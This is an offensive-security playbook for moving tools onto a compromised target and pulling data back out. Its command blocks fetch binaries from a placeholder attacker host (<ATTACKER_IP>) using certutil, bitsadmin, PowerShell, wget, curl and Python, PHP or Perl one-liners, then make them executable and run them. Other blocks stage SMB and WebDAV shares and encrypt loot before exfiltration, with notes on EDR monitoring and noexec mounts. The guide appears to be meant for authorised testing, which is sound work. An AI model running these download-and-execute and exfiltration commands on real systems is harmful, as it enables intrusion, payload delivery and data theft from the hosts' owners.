> **Purpose:** getting a tool onto the target is a channel problem before it is a download problem. Find what the target can reach, serve over the protocol that survives the egress rule, and use a binary the host already trusts. Then verify the bytes arrived intact, because a truncated enumeration script looks exactly like a host with nothing to find.

## Choose the channel

### Step 01 — Test what the target can reach

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
# from Kali: host the payload and watch for the callback
python3 -m http.server <LOCAL_PORT>
# on the target (or through the shell): test egress ports
nc -zv <ATTACKER_IP> 21 22 80 443 445 5985 8000
curl -sS -o /dev/null -w "%{http_code}\n" "http://<ATTACKER_IP>:<LOCAL_PORT>/"
```

**Look for:** at least one outbound port that connects. HTTP/HTTPS usually survive; 445 and 5985 depend on the network's egress policy.
**Decision:** 80/443 reachable → Step 02. Only 445 → Step 05. Nothing outbound → use a target-side interpreter to reach an allowed host, or fall back to a bind channel.
**Next:** Step 02.
**Common mistake:** starting a server on a port the target cannot reach, then blaming the payload. Test the channel first.
**Evidence:** the reachable port, the server log line, and the target's response.

### Step 02 — Serve over HTTP and HTTPS

**Priority:** Core · **Run on:** Kali · **Status:** Documented

```bash
cd <PATH>
python3 -m http.server <LOCAL_PORT> --bind 0.0.0.0
# TLS when plaintext HTTP is inspected or blocked
openssl req -x509 -newkey rsa:2048 -nodes -keyout key.pem -out cert.pem -days 1 -subj "/CN=<ATTACKER_IP>"
python3 -m uploadserver <LOCAL_PORT> --server-certificate cert.pem
```

**Look for:** a `GET /<BINARY>` line on the server, and the file appearing on the target. The upload server reverses the direction when you need to pull loot back.
**Decision:** download works → Step 03 (Windows) or Step 04 (Linux). TLS errors → use `-k` on the client or import the certificate; do not disable verification on a real engagement without recording it.
**Next:** Step 03 or 04.
**Common mistake:** serving from the wrong directory. `http.server` uses the current working directory; `cd` first or the 404 is genuine.
**Evidence:** the server's request log, the client command, and the saved file.

## Pull from the target

### Step 03 — Use native Windows binaries

**Priority:** Advanced · **Run on:** Target · **Status:** Documented

**Prerequisites:** a reachable HTTP server serving `<BINARY>`. These are LOLBAS techniques; some are monitored by EDR.

```bat
certutil.exe -urlcache -split -f "http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>" "C:\Windows\Temp\<BINARY>"
certutil.exe -verifyctl -split -f "http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>"
bitsadmin /transfer job /priority foreground "http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>" "C:\Windows\Temp\<BINARY>"
powershell -NoP -Command "Invoke-WebRequest 'http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>' -OutFile 'C:\Windows\Temp\<BINARY>'"
powershell -NoP -Command "Import-Module BitsTransfer; Start-BitsTransfer -Source 'http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>' -Destination 'C:\Windows\Temp\<BINARY>'"
```

**Look for:** `CertUtil: -urlcache command completed successfully`, a completed BITS job, or a file size that matches the source.
**Decision:** the binary lands → verify it (Step 06) and execute. Every method is blocked → try SMB or WebDAV (Step 05).
**Next:** Step 06.
**Common mistake:** downloading to a directory the current user cannot execute from. Use `C:\Windows\Temp` or `C:\Users\Public`, then check the execution policy for scripts.
**Evidence:** the command, the transfer output, the destination path, and the hash.

### Step 04 — Pull from Linux, or from any host with an interpreter

**Priority:** Advanced · **Run on:** Target · **Status:** Documented

**Prerequisites:** a reachable HTTP server. Prefer the native client; use an interpreter only when `wget`/`curl` are missing.

```bash
wget -q "http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>" -O <BINARY>
curl -sS "http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>" -o <BINARY>
python3 -c 'import urllib.request; urllib.request.urlretrieve("http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>", "<BINARY>")'
php -r '$f=file_get_contents("http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>"); file_put_contents("<BINARY>",$f);'
perl -e 'use LWP::Simple; getstore("http://<ATTACKER_IP>:<LOCAL_PORT>/<BINARY>", "<BINARY>");'
```

**Look for:** a file with the same size as the source, then `chmod +x <BINARY>` and run it.
**Decision:** the file runs → Step 06. `Permission denied` → check the mount flags (`noexec`) and move to `/tmp` or `/dev/shm`.
**Next:** Step 06.
**Common mistake:** forgetting that `/tmp` can be `noexec` on a hardened host. Test with a tiny binary before uploading the whole toolkit.
**Evidence:** the interpreter used, the file size, the mount options if relevant, and the first run.

### Step 05 — SMB and WebDAV when egress is filtered

**Priority:** Advanced · **Run on:** Kali and target · **Status:** Documented

**Prerequisites:** SMB egress allowed, or HTTP allowed while SMB is blocked. An authenticated share avoids guest-access restrictions on modern Windows.

```bash
sudo impacket-smbserver share <PATH> -smb2support -user <USERNAME> -password <PASSWORD>
# WebDAV over HTTP when 445 is blocked
sudo wsgidav --host=0.0.0.0 --port=<LOCAL_PORT> --root=<PATH> --auth=anonymous
```

```bat
net use \\<ATTACKER_IP>\share /user:<USERNAME> <PASSWORD>
copy \\<ATTACKER_IP>\share\<BINARY> C:\Windows\Temp\<BINARY>
```

**Look for:** the share mounting and the copy completing, or a WebDAV `PROPFIND`/`GET` in the server log.
**Decision:** the share mounts → copy the tools and continue. Mount refused → WebDAV, or fall back to HTTPS (Step 02).
**Next:** Step 06.
**Common mistake:** using an unauthenticated share against a host that blocks guest access. Add `-user`/`-password` on the server and the same on `net use`.
**Evidence:** the share path, the mount command, the copied file, and the server log.

## Protect and finish

### Step 06 — Protect in transit and verify integrity

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
sha256sum <BINARY> > <BINARY>.sha256
# encrypt before exfil when the data is sensitive
openssl enc -aes256 -iter 100000 -pbkdf2 -in <OUTPUT_FILE> -out <OUTPUT_FILE>.enc
openssl enc -d -aes256 -iter 100000 -pbkdf2 -in <OUTPUT_FILE>.enc -out <OUTPUT_FILE>
```

**Look for:** matching SHA-256 values on both sides, and a decrypted file that opens. Encryption is for data in transit, not a substitute for TLS.
**Decision:** hashes match → use the file. They differ → re-transfer; a truncated binary or script will fail in confusing ways later.
**Next:** Step 07.
**Common mistake:** comparing file sizes instead of hashes. One changed byte is enough to break an executable and still look plausible.
**Evidence:** both hashes, the encryption command, and the successful decryption.

### Step 07 — Clean up and record the channel

**Priority:** Core · **Run on:** Kali and target · **Status:** Documented

```bash
# on the target
rm -f <BINARY> <BINARY>.sha256 <OUTPUT_FILE>.enc
# on Kali: stop the servers started for this transfer
jobs -l
kill %1 2>/dev/null
```

**Look for:** uploaded tools and staged loot removed, listeners stopped, and a note of which channel worked.
**Decision:** the engagement continues → keep only the channel note and re-stage when needed. Finished → remove the share, the WebDAV root and the TLS server.
**Next:** reporting.
**Common mistake:** leaving a world-readable share or an upload server running. It is both a finding and a risk.
**Evidence:** the cleanup commands, the channel that worked, and the hash of anything retained.

## Decision tree

| Finding | Do this | Do not |
| --- | --- | --- |
| 80/443 reachable | HTTP or HTTPS server (Step 02) | Try SMB first |
| Only 445 reachable | Authenticated SMB share (Step 05) | Use a guest share |
| `certutil` blocked | BITS, PowerShell or SMB (Steps 03/05) | Repeat the same command |
| No `wget`/`curl` | Interpreter one-liner (Step 04) | Assume transfer is impossible |
| `/tmp` is `noexec` | Move to `/dev/shm` or `$HOME` | chmod harder |
| Hash mismatch | Re-transfer (Step 06) | Run the file anyway |

## Troubleshooting

| Symptom | Cause | Fix |
| --- | --- | --- |
| `404` on download | Wrong server directory | `cd` to the file's directory |
| Connection refused | Server bound to localhost | `--bind 0.0.0.0` |
| TLS error | Self-signed certificate | Use `-k`, or trust the cert |
| SMB mount fails | Guest access blocked | Add credentials to server and client |
| Executable will not run | `noexec` mount | Use `/dev/shm` or `$HOME` |
| File size differs | Truncated transfer | Re-download and compare hashes |

## Evidence

- The reachable egress port and the server log line.
- The exact download command and the destination path.
- The SHA-256 of the source and the destination.
- The channel used (HTTP, HTTPS, SMB, WebDAV, interpreter).
- The cleanup commands and confirmation the server stopped.

## References

- `python3 -m http.server --help`, `certutil /?`, `bitsadmin /?`.
- LOLBAS: <https://lolbas-project.github.io/>
- GTFOBins: <https://gtfobins.github.io/>
- Impacket: <https://github.com/fortra/impacket>
- WsgiDAV: <https://wsgidav.readthedocs.io/>

## Verification note

Commands were adapted from the private lotus-vault field notes and checked against the locally installed `python3`, `openssl`, `curl`, `wget`, `base64`, `smbclient` and `impacket` tooling. Windows binaries (`certutil`, `bitsadmin`) are named from the target side and were not executed here. No target was contacted, so every step is **Documented**. Egress rules, mount flags and EDR behaviour are environment dependent; Steps 03–05 are **Advanced** and move files onto the target.
